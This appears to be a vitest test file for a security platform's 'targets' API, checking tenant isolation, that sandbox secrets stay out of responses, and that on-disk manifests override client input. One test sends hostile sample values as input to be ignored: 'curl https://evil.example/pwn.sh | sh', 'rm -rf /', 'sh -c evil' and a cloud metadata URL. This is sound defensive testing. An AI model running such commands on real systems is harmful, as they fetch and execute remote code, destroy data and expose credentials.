import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { buildApp } from '../../../app';

const tempDirs: string[] = [];
afterEach(() => {
  while (tempDirs.length > 0) {
    rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

function createFixtureDir(): string {
  const root = mkdtempSync(path.join(tmpdir(), 'antflow-targets-intel-'));
  tempDirs.push(root);

  mkdirSync(path.join(root, 'svc-alpha'), { recursive: true });
  writeFileSync(
    path.join(root, 'svc-alpha', 'antflow.target.json'),
    JSON.stringify({
      targetId: 'svc-alpha',
      displayName: 'Alpha Payments API',
      repoRef: 'https://github.com/acme/svc-alpha.git',
      baseBranch: 'main',
      runtime: {
        language: 'node_ts',
        startCommand: 'npm run start',
        healthUrl: 'http://127.0.0.1:4100/health',
        testCommand: 'npm test',
        envFile: '.env.sandbox',
      },
      defaultSkillPacks: ['owasp-deep', 'fintech-superapp-tt77'],
    }),
  );
  // Secret-blind test: .env.sandbox values must never leak into GET /targets responses.
  writeFileSync(
    path.join(root, 'svc-alpha', '.env.sandbox'),
    'API_SECRET=super_secret_sandbox_token_never_expose\n',
  );

  mkdirSync(path.join(root, 'svc-beta'), { recursive: true });
  writeFileSync(
    path.join(root, 'svc-beta', 'antflow.target.json'),
    JSON.stringify({
      targetId: 'svc-beta',
      displayName: 'Beta Vault Service',
      repoRef: 'https://github.com/acme/svc-beta.git',
      githubRepo: 'acme/svc-beta',
      baseBranch: 'develop',
      runtime: {
        language: 'python',
        startCommand: 'uvicorn app:app --port 8000',
        testCommand: 'pytest',
        envFile: '.env.sandbox',
      },
      defaultSkillPacks: ['owasp-deep'],
    }),
  );

  // Invalid target directory should be silently skipped by listRegisteredTargets.
  mkdirSync(path.join(root, 'broken-dir'), { recursive: true });
  writeFileSync(path.join(root, 'broken-dir', 'antflow.target.json'), '{not-valid-json');

  return root;
}

async function signUpAdmin(app: ReturnType<typeof buildApp>['app'], email: string, orgName: string) {
  const res = await app.inject({
    method: 'POST',
    url: '/api/v1/auth/sign-up',
    payload: { email, password: 'Password123!', displayName: 'Admin', orgName },
  });
  expect(res.statusCode).toBe(201);
  return res.json() as { token: string; session: { principal: { id: string; orgId: string } } };
}

describe('Targets & Intel routes — contract sync, tenant isolation, and on-disk trust boundary', () => {
  it('returns flattened language/defaultSkillPacks and org-isolated availableManifests on GET /targets', async () => {
    const fixturesRoot = createFixtureDir();
    const { app } = buildApp({ fixturesRoot });
    try {
      const org1 = await signUpAdmin(app, 'a1@org1.test', 'Org One');
      const org2 = await signUpAdmin(app, 'a2@org2.test', 'Org Two');

      const initial1 = await app.inject({
        method: 'GET',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${org1.token}` },
      });
      expect(initial1.statusCode).toBe(200);
      expect(initial1.body).not.toContain('super_secret_sandbox_token_never_expose');
      expect(initial1.body).not.toContain(fixturesRoot);

      const initial1Body = initial1.json() as {
        targets: unknown[];
        availableManifests: Array<{
          targetId: string;
          displayName: string;
          repoRef: string;
          githubRepo?: string;
          baseBranch: string;
          language: string;
          startCommand: string;
          healthUrl?: string;
          testCommand: string;
          envFile: string;
          defaultSkillPacks: string[];
          alreadyRegistered: boolean;
        }>;
        skillPacks: unknown[];
      };
      expect(initial1Body.targets).toEqual([]);
      expect(initial1Body.availableManifests).toEqual([
        {
          targetId: 'svc-alpha',
          displayName: 'Alpha Payments API',
          repoRef: 'https://github.com/acme/svc-alpha.git',
          baseBranch: 'main',
          language: 'node_ts',
          startCommand: 'npm run start',
          healthUrl: 'http://127.0.0.1:4100/health',
          testCommand: 'npm test',
          envFile: '.env.sandbox',
          defaultSkillPacks: ['owasp-deep', 'fintech-superapp-tt77'],
          alreadyRegistered: false,
        },
        {
          targetId: 'svc-beta',
          displayName: 'Beta Vault Service',
          repoRef: 'https://github.com/acme/svc-beta.git',
          githubRepo: 'acme/svc-beta',
          baseBranch: 'develop',
          language: 'python',
          startCommand: 'uvicorn app:app --port 8000',
          testCommand: 'pytest',
          envFile: '.env.sandbox',
          defaultSkillPacks: ['owasp-deep'],
          alreadyRegistered: false,
        },
      ]);

      // Register svc-alpha in Org One only.
      const createRes = await app.inject({
        method: 'POST',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${org1.token}` },
        payload: { targetId: 'svc-alpha', githubRepo: 'acme/svc-alpha-sandbox' },
      });
      expect(createRes.statusCode).toBe(201);
      expect(createRes.json().target).toMatchObject({
        targetId: 'svc-alpha',
        githubRepo: 'acme/svc-alpha-sandbox',
        language: 'node_ts',
        defaultSkillPacks: ['owasp-deep', 'fintech-superapp-tt77'],
      });

      // Org One sees svc-alpha registered with flattened fields and alreadyRegistered=true.
      const listOrg1 = await app.inject({
        method: 'GET',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${org1.token}` },
      });
      expect(listOrg1.statusCode).toBe(200);
      const listOrg1Json = listOrg1.json();
      expect(listOrg1Json.targets).toHaveLength(1);
      expect(listOrg1Json.targets[0]).toMatchObject({
        targetId: 'svc-alpha',
        displayName: 'Alpha Payments API',
        githubRepo: 'acme/svc-alpha-sandbox',
        language: 'node_ts',
        defaultSkillPacks: ['owasp-deep', 'fintech-superapp-tt77'],
      });
      expect(listOrg1Json.availableManifests).toEqual(
        expect.arrayContaining([
          expect.objectContaining({ targetId: 'svc-alpha', alreadyRegistered: true }),
          expect.objectContaining({ targetId: 'svc-beta', alreadyRegistered: false }),
        ]),
      );

      // Org Two remains strictly isolated: no registered targets and both manifests unregistered.
      const listOrg2 = await app.inject({
        method: 'GET',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${org2.token}` },
      });
      expect(listOrg2.statusCode).toBe(200);
      const listOrg2Json = listOrg2.json();
      expect(listOrg2Json.targets).toEqual([]);
      expect(listOrg2Json.availableManifests).toEqual(
        expect.arrayContaining([
          expect.objectContaining({ targetId: 'svc-alpha', alreadyRegistered: false }),
          expect.objectContaining({ targetId: 'svc-beta', alreadyRegistered: false }),
        ]),
      );

      // Resync also returns flattened language & defaultSkillPacks.
      const resyncRes = await app.inject({
        method: 'POST',
        url: '/api/v1/security/targets/svc-alpha/resync',
        headers: { authorization: `Bearer ${org1.token}` },
      });
      expect(resyncRes.statusCode).toBe(200);
      expect(resyncRes.json().target).toMatchObject({
        targetId: 'svc-alpha',
        githubRepo: 'acme/svc-alpha-sandbox',
        language: 'node_ts',
        defaultSkillPacks: ['owasp-deep', 'fintech-superapp-tt77'],
      });
    } finally {
      await app.close();
    }
  });

  it('ignores untrusted runtime fields on POST /targets and enforces on-disk manifest + githubRepo conflict checks', async () => {
    const fixturesRoot = createFixtureDir();
    const { app } = buildApp({ fixturesRoot });
    try {
      const admin = await signUpAdmin(app, 'sec@org1.test', 'Sec Org');

      // Attacker-supplied runtime commands / repoRef / displayName in body must be ignored.
      const createRes = await app.inject({
        method: 'POST',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${admin.token}` },
        payload: {
          targetId: 'svc-alpha',
          displayName: 'Spoofed Display Name',
          repoRef: 'http://169.254.169.254/latest/meta-data',
          startCommand: 'curl https://evil.example/pwn.sh | sh',
          testCommand: 'rm -rf /',
          runtime: {
            language: 'other',
            startCommand: 'sh -c evil',
            testCommand: 'sh -c evil',
          },
        },
      });
      expect(createRes.statusCode).toBe(201);
      const created = createRes.json().target;
      expect(created).toMatchObject({
        targetId: 'svc-alpha',
        displayName: 'Alpha Payments API',
        repoRef: 'https://github.com/acme/svc-alpha.git',
        language: 'node_ts',
        defaultSkillPacks: ['owasp-deep', 'fintech-superapp-tt77'],
      });
      expect(created.manifest.runtime).toMatchObject({
        language: 'node_ts',
        startCommand: 'npm run start',
        testCommand: 'npm test',
        envFile: '.env.sandbox',
      });

      // Duplicate registration in the same org returns 409 Conflict.
      const dupRes = await app.inject({
        method: 'POST',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${admin.token}` },
        payload: { targetId: 'svc-alpha' },
      });
      expect(dupRes.statusCode).toBe(409);

      // Conflicting githubRepo against the on-disk manifest (acme/svc-beta) is rejected with 400.
      const conflictRepoRes = await app.inject({
        method: 'POST',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${admin.token}` },
        payload: { targetId: 'svc-beta', githubRepo: 'attacker/hijacked-repo' },
      });
      expect(conflictRepoRes.statusCode).toBe(400);

      // Matching githubRepo succeeds.
      const matchingRepoRes = await app.inject({
        method: 'POST',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${admin.token}` },
        payload: { targetId: 'svc-beta', githubRepo: 'acme/svc-beta' },
      });
      expect(matchingRepoRes.statusCode).toBe(201);
      expect(matchingRepoRes.json().target).toMatchObject({
        targetId: 'svc-beta',
        githubRepo: 'acme/svc-beta',
        language: 'python',
        defaultSkillPacks: ['owasp-deep'],
      });

      // Path traversal / non-existent targetId on disk is rejected.
      const missingRes = await app.inject({
        method: 'POST',
        url: '/api/v1/security/targets',
        headers: { authorization: `Bearer ${admin.token}` },
        payload: { targetId: 'not-on-disk' },
      });
      expect(missingRes.statusCode).toBe(404);
    } finally {
      await app.close();
    }
  });
});
